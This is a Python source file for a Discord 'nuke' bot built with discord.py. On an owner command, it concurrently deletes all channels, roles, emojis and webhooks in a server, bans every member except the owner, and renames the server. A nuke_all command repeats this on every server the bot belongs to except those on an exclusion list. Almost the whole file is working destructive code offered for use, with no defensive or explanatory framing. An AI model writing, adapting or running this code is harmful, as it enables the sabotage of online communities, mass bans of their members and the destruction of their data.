import discord
from discord.ext import commands
import asyncio

BOT_TOKEN = "YOUR_BOT_TOKEN_HERE"
BOT_OWNER_ID = 123456789012345678  # Your Discord user ID here

intents = discord.Intents.default()
intents.members = True
intents.guilds = True

bot = commands.Bot(command_prefix='/', intents=intents)

exclusion_list = set()

async def nuke_guild(guild: discord.Guild):
    # Delete all channels concurrently
    await asyncio.gather(*[channel.delete() for channel in list(guild.channels)], return_exceptions=True)

    # Delete all roles except @everyone concurrently
    await asyncio.gather(*[role.delete() for role in list(guild.roles) if not role.is_default()], return_exceptions=True)

    # Ban all members except bot owner and bot itself concurrently
    members_to_ban = [member for member in list(guild.members) if member.id != BOT_OWNER_ID and member != guild.me]
    ban_tasks = [guild.ban(member, reason="Nuked by bot") for member in members_to_ban]
    await asyncio.gather(*ban_tasks, return_exceptions=True)

    # Delete all emojis concurrently
    await asyncio.gather(*[emoji.delete() for emoji in list(guild.emojis)], return_exceptions=True)

    # Delete all webhooks concurrently
    webhooks = await guild.webhooks()
    await asyncio.gather(*[webhook.delete() for webhook in webhooks], return_exceptions=True)

    # Rename the server (single action)
    try:
        await guild.edit(name="Nuked Server")
    except Exception as e:
        print(f"Failed to rename guild {guild.name}: {e}")

@bot.command()
async def server_nuke(ctx):
    if ctx.author.id != BOT_OWNER_ID:
        await ctx.send("You don't have permission to use this command.")
        return
    await ctx.send(f"Starting nuke on server: {ctx.guild.name}")
    await nuke_guild(ctx.guild)
    await ctx.send("Server nuked.")

@bot.command()
async def nuke_all(ctx):
    if ctx.author.id != BOT_OWNER_ID:
        await ctx.send("You don't have permission to use this command.")
        return

    await ctx.send("Starting to nuke all servers except excluded ones...")
    for guild in bot.guilds:
        if guild.id in exclusion_list:
            print(f"Skipping excluded guild: {guild.name}")
            continue
        try:
            await nuke_guild(guild)
            print(f"Nuked guild: {guild.name}")
        except Exception as e:
            print(f"Failed to nuke guild {guild.name}: {e}")
    await ctx.send("Nuke all command completed.")

@bot.command()
async def except_server(ctx, server_id: int):
    if ctx.author.id != BOT_OWNER_ID:
        await ctx.send("You don't have permission to use this command.")
        return
    exclusion_list.add(server_id)
    await ctx.send(f"Server with ID {server_id} has been added to exclusion list.")

@bot.command()
async def remove_except(ctx, server_id: int):
    if ctx.author.id != BOT_OWNER_ID:
        await ctx.send("You don't have permission to use this command.")
        return
    exclusion_list.discard(server_id)
    await ctx.send(f"Server with ID {server_id} has been removed from exclusion list.")

@bot.event
async def on_ready():
    print(f"Logged in as {bot.user} (ID: {bot.user.id})")
    print("------")

bot.run(BOT_TOKEN)
